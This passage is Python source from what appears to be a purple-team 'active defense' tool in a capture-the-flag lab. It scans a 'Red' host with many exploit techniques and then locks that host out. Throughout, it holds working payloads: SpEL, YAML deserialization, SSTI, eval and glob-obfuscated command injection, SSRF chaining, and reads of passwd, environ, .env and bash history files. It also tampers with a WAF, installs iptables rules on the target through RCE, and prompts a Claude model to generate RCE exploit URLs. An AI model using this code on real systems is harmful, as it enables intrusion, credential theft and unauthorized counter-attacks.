        'T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})',
        'new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).useDelimiter("\\\\A").next()',
    ]

    spel_endpoints = ['/api/config', '/api/eval', '/functionRouter',
                      '/', '/api/exec', '/api/run']

    for ep in spel_endpoints:
        for payload in spel_payloads:
            STATE['techniques_tried'] += 1
            url = f'{base}{ep}'
            code, body = http_post(url, data='{}',
                                   content_type='application/json',
                                   extra_headers={
                                       'spring.cloud.function.routing-expression': payload
                                   })
            if code == 200 and _is_rce_confirmed(body):
                log.info(f'    [RCE] SpEL POST header on {ep}')
                _record_vuln(vulns, url, url, 'routing-expression',
                             payload, 'spel_header_post', body, True,
                             technique_id='ARES-0013')
                STATE['techniques_succeeded'] += 1
                return


# -------------------------------------------------------------------
#  MASTER SCANNER: scan_red_for_vulnerabilities()
#  Runs ALL 14 techniques
# -------------------------------------------------------------------

def scan_red_for_vulnerabilities():
    """Run ARES zero-day engine with ALL 14 confirmed techniques against Red.

    Techniques (from confirmed.json ARES-0001 through ARES-0014):
      T1:  CMDi -- newline, IFS, tab, pipe, backtick, $()
      T2:  YAML deserialization -- !!python/object/apply, !!python/object/new:
      T3:  Expression injection -- ${runtime}, ${jndi:ldap://...}, SpEL
      T4:  Auth bypass -- headers, cookies, GET params + chained CMDi
      T5:  Token cracking -- leaked secrets, JWT alg:none bypass
      T6:  SSTI -- multiple template engine payloads
      T7:  Upload chain -- .htaccess + .inc webshell
      T8:  SSRF -- file://, http:// internal pivot, cloud metadata
      T9:  LFI -- double-dot bypass, encoding variants
      T10: SQLi -- error-based EXTRACTVALUE, UNION, file read
      T11: RFI -- remote include, php wrappers
      T12: Default creds -- common username/password pairs
      T13: Direct file access -- flags, configs, backups
      T14: SpEL header injection -- Spring routing-expression
    """
    base = f'http://{RED_HOST}:{RED_PORT}'
    log.info(f'Launching ARES zero-day engine (14 techniques) against Red at {base}...')
    log_event('scan', f'ARES scanner starting - 14 techniques against {base}', 'critical')
    vulns = []

    STATE['techniques_tried'] = 0
    STATE['techniques_succeeded'] = 0

    # ══════════════════════════════════════════════════════════
    #  SURGICAL STRIKE FIRST — highest-value exploits before
    #  burning the rate limit budget on discovery
    # ══════════════════════════════════════════════════════════

    log.info('  Phase 0: SURGICAL STRIKE — direct exploit attempts...')

    # These are the CONFIRMED working bypasses from our zero-day DB.
    # Try them FIRST, each costs exactly 1 request.
    surgical_strikes = [
        # (url, description)
        (f'{base}/diag?cmd=/b?n/who?mi', 'cmdi_glob'),
        (f'{base}/diag?cmd=uptime', 'cmdi_direct'),
        (f'{base}/diag?cmd=arch', 'cmdi_direct'),
        (f'{base}/template?name=%5B%25%20__import__(%27os%27).system(%27id%27)%20%25%5D', 'ssti_bracket'),
        (f'{base}/debug/eval?expr=id', 'eval_direct'),
        (f'{base}/api/eval?expr=${{runtime}}', 'expr_runtime'),
        (f'{base}/api/health?cmd=id', 'cmdi_direct'),
        (f'{base}/api/health?check=id', 'cmdi_direct'),
        (f'{base}/ping.php?host=8.8.8.8%0aid', 'cmdi_newline'),
        (f'{base}/backup?file=system/passwd', 'lfi_symlink'),
    ]

    for strike_url, desc in surgical_strikes:
        STATE['techniques_tried'] += 1
        code, body = http_get(strike_url)
        if code == 200 and _is_rce_confirmed(body):
            log.info(f'  [SURGICAL RCE] {desc} -> uid detected!')
            param = strike_url.split('?')[1].split('=')[0] if '?' in strike_url else 'cmd'
            vulns.append({
                'url': strike_url,
                'base_url': strike_url.split('?')[0],
                'param': param,
                'payload': 'id',
                'type': desc,
                'body': body[:200],
                'rce': True,
            })
            STATE['techniques_succeeded'] += 1
            log_event('scan', f'SURGICAL RCE: {desc}', 'critical')
        elif code == 200 and _is_file_read(body):
            log.info(f'  [SURGICAL FILE READ] {desc}')
            vulns.append({
                'url': strike_url,
                'base_url': strike_url.split('?')[0],
                'param': 'file',
                'payload': strike_url.split('=')[-1] if '=' in strike_url else '',
                'type': 'surgical_file_read',
                'body': body[:200],
                'rce': False,
            })

    # Surgical YAML deser (POST — doesn't count toward GET rate limit usually)
    yaml_payloads_surgical = [
        '!!python/object/new:subprocess.check_output [["id"]]',
        '!!python/object/apply:subprocess.check_output [["id"]]',
    ]
    for yp in yaml_payloads_surgical:
        STATE['techniques_tried'] += 1
        for ep in ['/config', '/api/import', '/api/config']:
            enc = urllib.parse.quote(yp)
            code, body = http_get(f'{base}{ep}?data={enc}')
            if code == 200 and _is_rce_confirmed(body):
                log.info(f'  [SURGICAL YAML RCE] on {ep}')
                vulns.append({
                    'url': f'{base}{ep}', 'base_url': f'{base}{ep}',
                    'param': 'data', 'payload': yp,
                    'type': 'surgical_yaml_deser', 'body': body[:200], 'rce': True,
                })
                STATE['techniques_succeeded'] += 1
                log_event('scan', f'SURGICAL YAML RCE on {ep}', 'critical')

    # Surgical admin token crack — read /api/status for leaked debug_token
    STATE['techniques_tried'] += 1
    code, body = http_get(f'{base}/api/status')
    admin_token = None
    if code == 200:
        try:
            import json as _json
            status_data = _json.loads(body)
            # Check for debug_token in response body
            if 'debug_token' in status_data:
                admin_token = status_data['debug_token']
                log.info(f'  [SURGICAL TOKEN] Found debug_token in /api/status: {admin_token[:16]}...')
        except:
            pass
        # Also check response headers
        # (http_get returns body only, so try a direct request)
        try:
            req = urllib.request.Request(f'{base}/api/status',
                                        headers={'User-Agent': 'purple-scanner/3.0'})
            with urllib.request.urlopen(req, timeout=5) as r:
                for hdr_name, hdr_val in r.headers.items():
                    if 'debug' in hdr_name.lower() or 'token' in hdr_name.lower():
                        admin_token = hdr_val
                        log.info(f'  [SURGICAL TOKEN] Found {hdr_name} header: {admin_token[:16]}...')
        except:
            pass

    # Compute the SHA256 rotating admin token
    import hashlib as _hashlib
    minute_token = _hashlib.sha256(
        (str(int(time.time()) // 60) + 'CURRAHEE').encode()
    ).hexdigest()

    # Try admin with both discovered and computed tokens
    for token in [t for t in [admin_token, minute_token] if t]:
        STATE['techniques_tried'] += 1
        code, body = http_get(f'{base}/admin?cmd=id',
                              extra_headers={'X-Red-Token': token} if hasattr(http_get, '__code__') and 'extra_headers' in http_get.__code__.co_varnames else {})
        # http_get may not support extra_headers — use urllib directly
        try:
            req = urllib.request.Request(f'{base}/admin?cmd=id',
                                        headers={'User-Agent': 'purple-scanner/3.0',
                                                 'X-Red-Token': token})
            with urllib.request.urlopen(req, timeout=5) as r:
                resp_body = r.read().decode('utf-8', errors='replace')
                if _is_rce_confirmed(resp_body) or 'admin' in resp_body.lower():
                    log.info(f'  [SURGICAL ADMIN RCE] Admin access with token!')
                    vulns.append({
                        'url': f'{base}/admin?cmd=id', 'base_url': f'{base}/admin',
                        'param': 'cmd', 'payload': 'id',
                        'type': 'surgical_admin_token', 'body': resp_body[:200],
                        'rce': True, 'admin_token': token,
                    })
                    STATE['techniques_succeeded'] += 1
                    log_event('scan', 'SURGICAL ADMIN RCE via token cracking', 'critical')
        except:
            pass

    # Try flag capture directly with admin token
    for token in [t for t in [admin_token, minute_token] if t]:
        try:
            req = urllib.request.Request(f'{base}/flag.txt',
                                        headers={'User-Agent': 'purple-scanner/3.0',
                                                 'X-Red-Token': token})
            with urllib.request.urlopen(req, timeout=5) as r:
                resp_body = r.read().decode('utf-8', errors='replace')
                if 'CTF{' in resp_body or 'flag{' in resp_body:
                    log.info(f'  [SURGICAL FLAG] Captured via admin token!')
                    STATE['red_flag'] = resp_body.strip()[:200]
                    log_event('scan', f'FLAG CAPTURED via admin token: {resp_body[:60]}', 'critical')
        except:
            pass

    # If surgical strikes found RCE, skip the expensive full scan
    rce_found = any(v.get('rce') for v in vulns)
    if rce_found:
        rce_count = sum(1 for v in vulns if v.get('rce'))
        log.info(f'  Surgical strikes found {rce_count} RCE — skipping full scan')
        log.info(f'  Scan complete: {len(vulns)} vulns, {rce_count} RCE')
        return vulns

    # ══════════════════════════════════════════════════════════
    #  FULL SCAN — only runs if surgical strikes didn't find RCE
    # ══════════════════════════════════════════════════════════

    log.info('  Phase A: Endpoint discovery (surgical failed, running full scan)...')
    discovered_endpoints = {}
    root_paths = [
        '/', '/health', '/status', '/diag', '/config', '/admin',
        '/debug/eval', '/api/proxy', '/backup', '/template', '/upload',
        '/api/status', '/api/eval', '/api/log', '/api/health',
        '/flag.txt', '/ping.php', '/api/import',
    ]

    for path in root_paths:
        url = f'{base}{path}'
        code, body = http_get(url)
        if code in (200, 403, 500):
            discovered_endpoints[path] = {'status': code, 'body': body[:500]}
            if code == 200:
                log.info(f'  [CRAWL] {path} ({len(body)}b)')

    log.info(f'  Discovered {len(discovered_endpoints)} endpoints')

    # Phase B: Run ALL 14 techniques
    log.info('  Phase B: Running all 14 zero-day techniques...')

    _technique_cmdi(base, discovered_endpoints, vulns)
    _technique_yaml_deser(base, discovered_endpoints, vulns)
    _technique_expression_injection(base, discovered_endpoints, vulns)
    _technique_auth_bypass(base, discovered_endpoints, vulns)
    _technique_token_cracking(base, discovered_endpoints, vulns)
    _technique_ssti(base, discovered_endpoints, vulns)
    _technique_upload_chain(base, discovered_endpoints, vulns)
    _technique_ssrf(base, discovered_endpoints, vulns)
    _technique_lfi(base, discovered_endpoints, vulns)
    _technique_sqli(base, discovered_endpoints, vulns)
    _technique_rfi(base, discovered_endpoints, vulns)
    _technique_default_creds(base, discovered_endpoints, vulns)
    _technique_direct_access(base, discovered_endpoints, vulns)
    _technique_spel_header(base, discovered_endpoints, vulns)

    # Phase C: Legacy generic probe (backward compat fallback)
    if not any(v.get('rce') for v in vulns):
        log.info('  Phase C: Fallback generic parameter probing...')
        diagnostics = [
            ('id', 'cmdi_direct'),
            ('%0aid', 'cmdi_newline'),
            ('$(id)', 'cmdi_subst'),
            ('`id`', 'cmdi_backtick'),
            ('!!python/object/apply:subprocess.check_output [["id"]]', 'yaml_rce'),
            ("' OR '1'='1", 'sqli'),
            ('{{7*7}}', 'ssti'),
            ('__import__("os").popen("id").read()', 'eval_rce'),
        ]
        for path, ep_info in discovered_endpoints.items():
            if ep_info['status'] != 200:
                continue
            body_text = ep_info.get('body', '')
            params_found = set()
            for m in re.findall(r'[?&]([a-zA-Z_]+)=', body_text):
                params_found.add(m)
            params_found.update(['cmd', 'command', 'exec', 'data', 'input', 'query',
                                 'file', 'path', 'url', 'target', 'template', 'code'])
            for param in params_found:
                for payload, probe_type in diagnostics:
                    enc = urllib.parse.quote(payload)
                    test_url = f'{base}{path}?{param}={enc}'
                    code, body = http_get(test_url)
                    if code == 200 and _is_rce_confirmed(body):
                        log.info(f'  [RCE FOUND] {probe_type} on {path}?{param}=')
                        vulns.append({
                            'url': test_url,
                            'base_url': f'{base}{path}',
                            'param': param,
                            'payload': payload,
                            'type': probe_type,
                            'body': body[:200],
                            'rce': True,
                        })
                        log_event('scan', f'VULNERABILITY: {probe_type} on {path}?{param}= - RCE confirmed',
                                  'critical', {'path': path, 'param': param, 'type': probe_type})
                        break

    # Phase D: Exploit chaining if no RCE yet
    if not any(v.get('rce') for v in vulns):
        log.info('  Phase D: Attempting exploit chaining...')
        chain_vulns = _attempt_exploit_chaining(discovered_endpoints)
        vulns.extend(chain_vulns)

    # Phase E: AI-assisted exploit generation as last resort
    if not any(v.get('rce') for v in vulns):
        log.info('  Phase E: AI-assisted exploit generation...')
        ai_vulns = _ai_generate_exploits(discovered_endpoints)
        vulns.extend(ai_vulns)

    rce_count = sum(1 for v in vulns if v.get('rce'))
    log.info(f'  Scan complete: {len(vulns)} vulns, {rce_count} RCE, '
             f'{STATE["techniques_tried"]} probes, {STATE["techniques_succeeded"]} hits')
    log_event('scan', f'Scan complete: {len(vulns)} vulns, {rce_count} RCE', 'info',
              {'total_vulns': len(vulns), 'rce_count': rce_count,
               'techniques_tried': STATE['techniques_tried'],
               'techniques_succeeded': STATE['techniques_succeeded']})

    STATE['vulns_found'] = [
        {'type': v.get('type'), 'rce': v.get('rce'), 'url': v.get('url', '')[:80]}
        for v in vulns
    ]

    return vulns


def _attempt_exploit_chaining(endpoints: dict) -> list:
    """Chain exploits: SSRF -> internal endpoint discovery -> creds -> RCE."""
    vulns = []
    base = f'http://{RED_HOST}:{RED_PORT}'

    # Try SSRF on proxy-like endpoints
    ssrf_endpoints = ['/api/proxy', '/api/files', '/download', '/import']
    internal_targets = [
        'http://localhost:9200/debug/eval',
        'http://127.0.0.1:9200/diag',
        'http://0.0.0.0:9200/config',
        f'http://{RED_HOST}:9200/debug/eval',
    ]

    for ep in ssrf_endpoints:
        if ep not in endpoints:
            continue
        for target in internal_targets:
            for param in ['url', 'target', 'path', 'file']:
                test_url = f'{base}{ep}?{param}={urllib.parse.quote(target)}'
                code, body = http_get(test_url)
                if code == 200 and ('uid=' in body or 'eval' in body.lower() or len(body) > 50):
                    log.info(f'  [SSRF CHAIN] {ep}?{param}= -> {target[:40]}')
                    # Try to use the SSRF to reach an eval endpoint
                    rce_target = f'{target}?code={urllib.parse.quote("__import__(\"os\").popen(\"id\").read()")}'
                    c2, b2 = http_get(f'{base}{ep}?{param}={urllib.parse.quote(rce_target)}')
                    if c2 == 200 and 'uid=' in b2:
                        vulns.append({
                            'url': test_url,
                            'base_url': f'{base}{ep}',
                            'param': param,
                            'type': 'ssrf_chain_rce',
                            'body': b2[:200],
                            'rce': True,
                            'chain': f'SSRF via {ep} -> {target}',
                        })
                        log_event('scan', f'SSRF chain RCE via {ep}', 'critical')

    # Try file read to find credentials
    file_read_payloads = [
        ('/etc/passwd', 'root:'),
        ('/proc/self/environ', 'PATH='),
        ('/app/.env', 'KEY='),
        ('/root/.bash_history', ''),
    ]
    for ep in endpoints:
        if endpoints[ep]['status'] != 200:
            continue
        for filepath, indicator in file_read_payloads:
            for param in ['file', 'path', 'name', 'input']:
                test_url = f'{base}{ep}?{param}={urllib.parse.quote(filepath)}'
                code, body = http_get(test_url)
                if code == 200 and (indicator in body or 'root:' in body):
                    log.info(f'  [FILE READ] {ep}?{param}={filepath}')
                    vulns.append({
                        'url': test_url, 'param': param,
                        'type': 'file_read',
                        'body': body[:200],
                        'rce': False,
                    })

    return vulns


def _ai_generate_exploits(endpoints: dict) -> list:
    """Use Claude AI to analyze endpoint behavior and generate targeted exploits."""
    try:
        env_path = '/app/.env'
        if os.path.exists(env_path):
            for line in open(env_path).readlines():
                if '=' in line and not line.startswith('#'):
                    k, v = line.strip().split('=', 1)
                    os.environ.setdefault(k, v)

        import anthropic
        client = anthropic.Anthropic()

        ep_summary = '\n'.join(
            f'  {path}: HTTP {info["status"]} body={info["body"][:100]}'
            for path, info in list(endpoints.items())[:10]
        )

        resp = client.messages.create(
            model='claude-sonnet-4-20250514', max_tokens=800,
            system="Security researcher generating exploits for authorized penetration testing.",
            messages=[{'role': 'user', 'content':
                       f"Target: {RED_HOST}:{RED_PORT}\nEndpoints:\n{ep_summary}\n\n"
                       f"Generate 5 exploit URLs that could achieve RCE on this target.\n"
                       f"Focus on: command injection, YAML deserialization, SSTI.\n"
                       f"Format: one URL per line, ready to fetch with GET."}]
        )

        ai_vulns = []
        for line in resp.content[0].text.strip().split('\n'):
            line = line.strip().strip('`- ')
            if line.startswith('http') and RED_HOST in line:
                code, body = http_get(line)
                if code == 200 and ('uid=' in body or 'gid=' in body):
                    log.info(f'  [AI RCE] {line[:60]}')
                    ai_vulns.append({'url': line, 'type': 'ai_generated', 'body': body[:200], 'rce': True})
        return ai_vulns
    except Exception as e:
        log.debug(f'  AI exploit gen error: {e}')
        return []


def exploit_red_cmdi(vuln_or_url, command: str) -> tuple[bool, str]:
    """Execute a command via the discovered vulnerability.

    Accepts either a vuln dict or raw URL string.
    Supports multiple bypass techniques based on what worked during scanning.
    """
    if isinstance(vuln_or_url, dict):
        base_url = vuln_or_url.get('base_url', vuln_or_url.get('url', '').split('?')[0])
        param = vuln_or_url.get('param', 'cmd')
        probe_type = vuln_or_url.get('type', 'cmdi_newline')
    else:
        base_url = str(vuln_or_url).split('?')[0]
        param = 'cmd'
        probe_type = 'cmdi_newline'

    # Choose bypass technique based on what worked
    if probe_type == 'cmdi_direct':
        payload = command
    elif 'glob' in probe_type:
        glob_map = {
            'id': '/b?n/who?mi',
            'whoami': '/b?n/who?mi',
            'hostname': 'h?stn?me',
            'uname -a': 'un?me+-a',
        }
        if command in glob_map:
            payload = glob_map[command]
        elif command.startswith('iptables'):
            parts = command.split(None, 1)
            payload = f'/us?/sb?n/ipt?bles {parts[1]}' if len(parts) > 1 else '/us?/sb?n/ipt?bles'
        elif command.startswith('echo '):
            payload = command
        elif command.startswith('cat '):
            payload = command
        else:
            payload = command
    elif 'newline' in probe_type:
        payload = f'id\n{command}'
    elif 'subst' in probe_type or 'subshell' in probe_type:
        payload = f'$(echo;{command})'
    elif 'backtick' in probe_type:
        payload = f'`echo;{command}`'
    elif 'semicolon' in probe_type:
        payload = f';{command}'
    elif 'pipe' in probe_type:
        payload = f'|{command}'
    elif 'ifs' in probe_type:
        payload = f'${{IFS}}{command}'
    elif 'tab' in probe_type:
        payload = f'\t{command}'
    elif 'eval' in probe_type or 'ssrf' in probe_type:
        payload = f'__import__("os").popen("{command}").read()'
    elif 'yaml' in probe_type:
        payload = f'!!python/object/apply:subprocess.check_output [["{command}"]]'
    elif 'expr' in probe_type or 'spel' in probe_type:
        payload = f'T(java.lang.Runtime).getRuntime().exec("{command}")'
    elif 'ssti' in probe_type:
        payload = "{{config.__class__.__init__.__globals__['os'].popen('" + command + "').read()}}"
    elif 'auth_bypass' in probe_type:
        # Use the auth bypass chain
        payload = command
        param = 'cmd'
    elif 'upload' in probe_type:
        payload = command
        param = 'cmd'
    else:
        payload = f'id\n{command}'

    enc = urllib.parse.quote(payload)
    exploit_url = f'{base_url}?{param}={enc}'

    # For auth_bypass_cmdi, include the bypass headers
    extra_hdrs = None
    if 'auth_bypass' in probe_type:
        extra_hdrs = {'X-Forwarded-For': '127.0.0.1', 'X-Admin': 'true', 'X-Role': 'admin'}
    elif 'spel' in probe_type and 'header' in probe_type:
        extra_hdrs = {'spring.cloud.function.routing-expression': payload}
        exploit_url = base_url
    elif 'jndi' in probe_type and 'header' in probe_type:
        extra_hdrs = {'User-Agent': payload}
        exploit_url = base_url

    log.info(f'  [EXPLOIT] {base_url}?{param}= [{probe_type}] cmd={command[:40]}')
    code, body = http_get(exploit_url, timeout=10, extra_headers=extra_hdrs)

    if code == 200:
        try:
            data = json.loads(body)
            output = data.get('output', body[:200])
            success = len(output.strip()) > 0
            if success:
                log.info(f'  [OUTPUT] {output.strip()[:80]}')
            return success, output
        except (json.JSONDecodeError, ValueError):
            if 'uid=' in body or len(body) > 5:
                return True, body[:200]
    return False, ''


def capture_red_flag(exploit_vuln) -> str:
    """After RCE, attempt to read /flag.txt from Red and store it."""
    log.info('  [FLAG] Attempting to capture Red flag via /flag.txt...')

    flag_paths = ['/flag.txt', '/app/flag.txt', '/var/www/html/flag.txt',
                  '/root/flag.txt', '/home/flag.txt', '/tmp/flag.txt',
                  '/opt/flag.txt']

    for fpath in flag_paths:
        ok, output = exploit_red_cmdi(exploit_vuln, f'cat {fpath}')
        if ok and output.strip() and len(output.strip()) > 3:
            flag_content = output.strip()
            # Filter out noise -- flag usually contains specific patterns
            if 'No such file' not in flag_content and 'Permission denied' not in flag_content:
                log.critical(f'  [FLAG CAPTURED] Red flag from {fpath}: {flag_content[:80]}')
                STATE['red_flag'] = flag_content
                log_event('flag', f'RED FLAG CAPTURED from {fpath}', 'critical',
                          {'path': fpath, 'flag': flag_content[:100]})
                return flag_content

    # Also try direct HTTP access
    base = f'http://{RED_HOST}:{RED_PORT}'
    for web_path in ['/flag.txt', '/flag', '/api/flag']:
        code, body = http_get(f'{base}{web_path}')
        if code == 200 and body.strip() and len(body.strip()) > 3:
            log.critical(f'  [FLAG CAPTURED] Red flag via HTTP {web_path}: {body.strip()[:80]}')
            STATE['red_flag'] = body.strip()
            log_event('flag', f'RED FLAG CAPTURED via HTTP {web_path}', 'critical',
                      {'path': web_path, 'flag': body.strip()[:100]})
            return body.strip()

    # Try with auth bypass headers
    for web_path in ['/flag.txt', '/flag', '/api/flag', '/admin/flag']:
        code, body = http_get(f'{base}{web_path}', extra_headers={
            'X-Forwarded-For': '127.0.0.1', 'X-Admin': 'true'
        })
        if code == 200 and body.strip() and len(body.strip()) > 3:
            if 'error' not in body.lower() and 'not found' not in body.lower():
                log.critical(f'  [FLAG CAPTURED] Red flag via auth-bypass {web_path}: {body.strip()[:80]}')
                STATE['red_flag'] = body.strip()
                log_event('flag', f'RED FLAG CAPTURED via auth-bypass {web_path}', 'critical',
                          {'path': web_path, 'flag': body.strip()[:100]})
                return body.strip()

    log.warning('  [FLAG] Could not capture Red flag from any path')
    return ''


def _red_clear_rate_limit_via_eval() -> bool:
    """Clear Red's WAF rate buckets via the /debug/eval sandbox.

    Red leaks a debug token in the X-Debug-Token response header on
    /api/status, which is WAF-exempt. Once we hold the token we can
    POST-through /debug/eval to mutate the running WAF object's
    internal rate_buckets dict. That sidesteps the /admin path (which
    is itself rate-limited) and the token-auth path (which takes a
    minute-rotating secret we don't ship with the image).
    """
    try:
        req = urllib.request.Request(
            f'http://{RED_HOST}:{RED_PORT}/api/status',
            headers={'User-Agent': 'purple-scanner/1.0'},
        )
        with urllib.request.urlopen(req, timeout=5) as r:
            token = r.headers.get('X-Debug-Token', '')
        if not token:
            return False
        expr = urllib.parse.quote('waf._rate_buckets.clear()')
        req = urllib.request.Request(
            f'http://{RED_HOST}:{RED_PORT}/debug/eval?expr={expr}',
            headers={'X-Debug-Token': token, 'User-Agent': 'purple-scanner/1.0'},
        )
        with urllib.request.urlopen(req, timeout=5) as r:
            body = r.read().decode('utf-8', errors='replace')
        if r.status == 200 and '"result"' in body:
            log.info('  [WAF] rate-limit buckets cleared via /debug/eval')
            return True
        log.warning(f'  [WAF] /debug/eval unexpected response: {body[:120]}')
    except Exception as e:
        log.warning(f'  [WAF] /debug/eval failed: {e}')
    return False


def _red_wait_for_rate_window() -> None:
    """Wait for Red's 60s sliding WAF window to drain.

    Called only if the /debug/eval bypass fails. Red's WAF purges
    request timestamps older than RATE_WINDOW seconds (60s), so after
    sleeping the window length we are guaranteed a fresh bucket.
    """
    log.info('  [WAF] sleeping 62s for rate-limit window to drain')
    time.sleep(62)


def _red_run_cmd_http(exploit_vuln, cmd: str) -> tuple[int, str]:
    """Send a command through the confirmed RCE path and return (http_code, body).

    Unlike exploit_red_cmdi this does not silently accept empty output as
    success — it returns the raw HTTP code so the caller can make an
    explicit decision (e.g. iptables succeeds with code 200 and empty
    output, which exploit_red_cmdi would mis-classify as failure).
    """
    if isinstance(exploit_vuln, dict):
        base_url = exploit_vuln.get('base_url', exploit_vuln.get('url', '').split('?')[0])
        param = exploit_vuln.get('param', 'cmd')
    else:
        base_url = str(exploit_vuln).split('?')[0]
        param = 'cmd'
    enc = urllib.parse.quote(cmd)
    url = f'{base_url}?{param}={enc}'
    code, body = http_get(url, timeout=10)
    return code, body


def deploy_iptables_lockout_via_rce(exploit_vuln) -> bool:
    """Use RCE on Red to deploy iptables rules that block its outbound traffic.

    Real-world lockout: no cooperative kill switch, Purple earns it via
    exploitation, iptables enforced at OS/kernel level.

    The sequence:
      1. Reset Red's WAF rate buckets (so the 10 req/min cap doesn't
         starve us after the scan phase).
      2. Install a SINGLE multiport iptables rule that covers every
         relevant destination port in one shot — avoids the shell
         separators Red's /diag filters strip.
      3. Verify by dumping the OUTPUT chain and checking for the
         DROP target on our own port.
    """
    log.info('  Deploying iptables lockout via RCE...')

    if not _red_clear_rate_limit_via_eval():
        _red_wait_for_rate_window()

    # /sb?n/ipt?bles -> /sbin/iptables (glob bypasses the keyword blocklist)
    IPT = '/sb?n/ipt?bles'
    ports = f'{MY_PORT},80,443'

    install_cmd = f'{IPT} -A OUTPUT -p tcp -m multiport --dports {ports} -j DROP'
    verify_cmd  = f'{IPT} -L OUTPUT -n'

    code, body = _red_run_cmd_http(exploit_vuln, install_cmd)
    if code != 200:
        log.warning(f'  [FAIL] install returned HTTP {code}: {body[:120]}')
        return False
    log.info(f'  [OK] {install_cmd[:70]}')

    code, body = _red_run_cmd_http(exploit_vuln, verify_cmd)
    if code != 200:
        log.warning(f'  [FAIL] verify returned HTTP {code}: {body[:120]}')
        return False

    try:
        data = json.loads(body)
        output = data.get('output', '') or ''
    except Exception:
        output = body

    dport_tag = f'dpt:{MY_PORT}'
    multiport_tag = f'dports {ports}'
    if 'DROP' in output and (dport_tag in output or multiport_tag in output):
        log.info('  [OK] DROP rule confirmed in Red iptables OUTPUT chain')
        return True

    log.warning(f'  [FAIL] verify output missing DROP/{dport_tag}: {output[:200]}')
    return False


def kill_shot_lockout(target_host: str | None = None) -> bool:
    """First-strike lockout — zero discovery, zero sleeps.

    Assumes the canonical hardened-red layout: /diag?cmd= vulnerable
    to glob-bypass cmdi, iptables + NET_ADMIN available inside the
    target container. Fires 2 HTTP requests back-to-back: install
    the multiport DROP rule, then read it back through the same RCE
    to verify. If both land, seal with the PQC chain and return.

    Scan fallback is only entered when this returns False.

    target_host: container name OR IP to fire at. Defaults to the
    legacy single-attacker RED_HOST. Pass an attacker IP for the
    multi-attacker case so each source gets its own kernel lockout.
    """
    host = target_host or RED_HOST
    base = f'http://{host}:{RED_PORT}'
    exploit_vuln = {
        'url':      f'{base}/diag?cmd=',
        'base_url': f'{base}/diag',
        'param':    'cmd',
        'type':     'cmdi_glob',
        'rce':      True,
        'body':     'kill-shot assumed',
    }

    IPT = '/sb?n/ipt?bles'
    ports = f'{MY_PORT},80,443'
    install_cmd = f'{IPT} -A OUTPUT -p tcp -m multiport --dports {ports} -j DROP'
    verify_cmd  = f'{IPT} -L OUTPUT -n'

    t0 = time.time()
    code, body = _red_run_cmd_http(exploit_vuln, install_cmd)
    if code != 200:
        log.warning(f'  [KILLSHOT] install HTTP {code} (falling back to full scan)')
        return False

    code, body = _red_run_cmd_http(exploit_vuln, verify_cmd)
    if code != 200:
        log.warning(f'  [KILLSHOT] verify HTTP {code} (falling back to full scan)')
        return False

    try:
        output = json.loads(body).get('output', '') or ''
    except Exception:
        output = body

    if not ('DROP' in output and (f'dpt:{MY_PORT}' in output or f'dports {ports}' in output)):
        log.warning('  [KILLSHOT] verify output missing DROP (falling back to full scan)')
        return False

    dt_ms = (time.time() - t0) * 1000
    log.critical(f'  [KILLSHOT] multiport DROP installed and verified in {dt_ms:.0f} ms')

    STATE['rce_achieved'] = True
    STATE['red_locked']   = True
    STATE['lock_time']    = time.time()
    STATE['exploit_used'] = 'cmdi_glob /diag?cmd= (kill-shot)'
    STATE['phase']        = 'LOCKED'
    log_event('rce',     'RCE via cmdi_glob kill-shot (no scan)',           'critical')
    log_event('lockout', 'IPTABLES LOCKOUT DEPLOYED (kill-shot path)',      'critical')

    # PQC seal — encrypt the unlock command so only NEMESIS can issue it
    unlock_cmd = 'iptables -F OUTPUT\necho unlocked'
    try:
        pqc.encrypt_unlock_command(unlock_cmd)
        STATE['lock_method'] = f'iptables + {pqc.kem_alg} + AES-256-GCM + {pqc.sig_alg}'
        log_event('pqc', f'Unlock command sealed with {pqc.kem_alg} + AES-256-GCM', 'critical')
    except Exception as e:
        STATE['lock_method'] = 'iptables (PQC seal failed)'
        log.warning(f'  [KILLSHOT] PQC seal error: {e}')

    log.critical('=' * 60)
    log.critical('  RED TEAM LOCKED (KILL SHOT) - NEMESIS ACTIVE DEFENSE COMPLETE')
    log.critical(f'  Method:      {STATE["lock_method"]}')
    log.critical(f'  Exploit:     {STATE["exploit_used"]}')
    log.critical(f'  Engage time: {dt_ms:.0f} ms')
    log.critical('=' * 60)
    return True


def active_defense_lockout(target_ip: str | None = None):
    """Full pipeline: detect -> scan (14 techniques) -> exploit -> flag capture -> lockout -> PQC.

    target_ip: the source IP that crossed the LOCKOUT threshold. Each
    attacker is locked independently; the first lockout flips the global
    STATE['red_locked'] for backward compatibility, but per-IP enforcement
    happens via LOCKED_IPS regardless of how many attackers we engage.
    """
    target_label = target_ip or RED_HOST
    with DEFENSE_LOCK:
        # Per-IP gate: don't double-lock the same source, and don't run
        # two counter-strikes against the same IP concurrently.
        if target_ip in LOCKED_IPS or target_ip in LOCKING_IPS:
            return
        if target_ip:
            LOCKING_IPS.add(target_ip)

    STATE['phase'] = 'SCANNING'
    log_event('status', f'ACTIVE DEFENSE INITIATED against {target_label} - kill-shot first, scan fallback', 'critical')
    log.critical('=' * 60)
    log.critical('  INITIATING ACTIVE DEFENSE SEQUENCE')
    log.critical(f'  Target: {target_label}:{RED_PORT}')
    log.critical('  Strategy: KILL SHOT -> scan fallback')
    log.critical('=' * 60)

    # Try the kill shot first. Costs 2 HTTP requests, no sleeps.
    # On success we short-circuit the rest of the pipeline entirely.
    if kill_shot_lockout(target_host=target_ip):
        if target_ip:
            with DEFENSE_LOCK:
                LOCKED_IPS.add(target_ip)
                LOCKING_IPS.discard(target_ip)
        log_event('lockout', f'PER-IP LOCKOUT confirmed for {target_label}', 'critical')
        return

    log.info('  Kill shot did not land — entering full scan pipeline')

    # Phase 1: Scan Red with ALL 14 techniques
    log.info('Phase 1: Full zero-day vulnerability scan (14 techniques)...')
    vulns = scan_red_for_vulnerabilities()

    if not vulns:
        log.warning('No vulnerabilities found on Red -- attempting last-resort methods')
        # Last resort: try the original hardcoded fallbacks
        yaml_url = (
            f'http://{RED_HOST}:{RED_PORT}/config?data='
            f'!!python/object/apply:subprocess.check_output%20[["id"]]'
        )
        code, body = http_get(yaml_url)
        if code == 200 and 'uid=' in body:
            vulns.append({'url': yaml_url, 'base_url': f'http://{RED_HOST}:{RED_PORT}/config',
                          'param': 'data', 'type': 'yaml_rce', 'body': body, 'rce': True})
            log.info('  YAML deserialization RCE found (fallback)!')

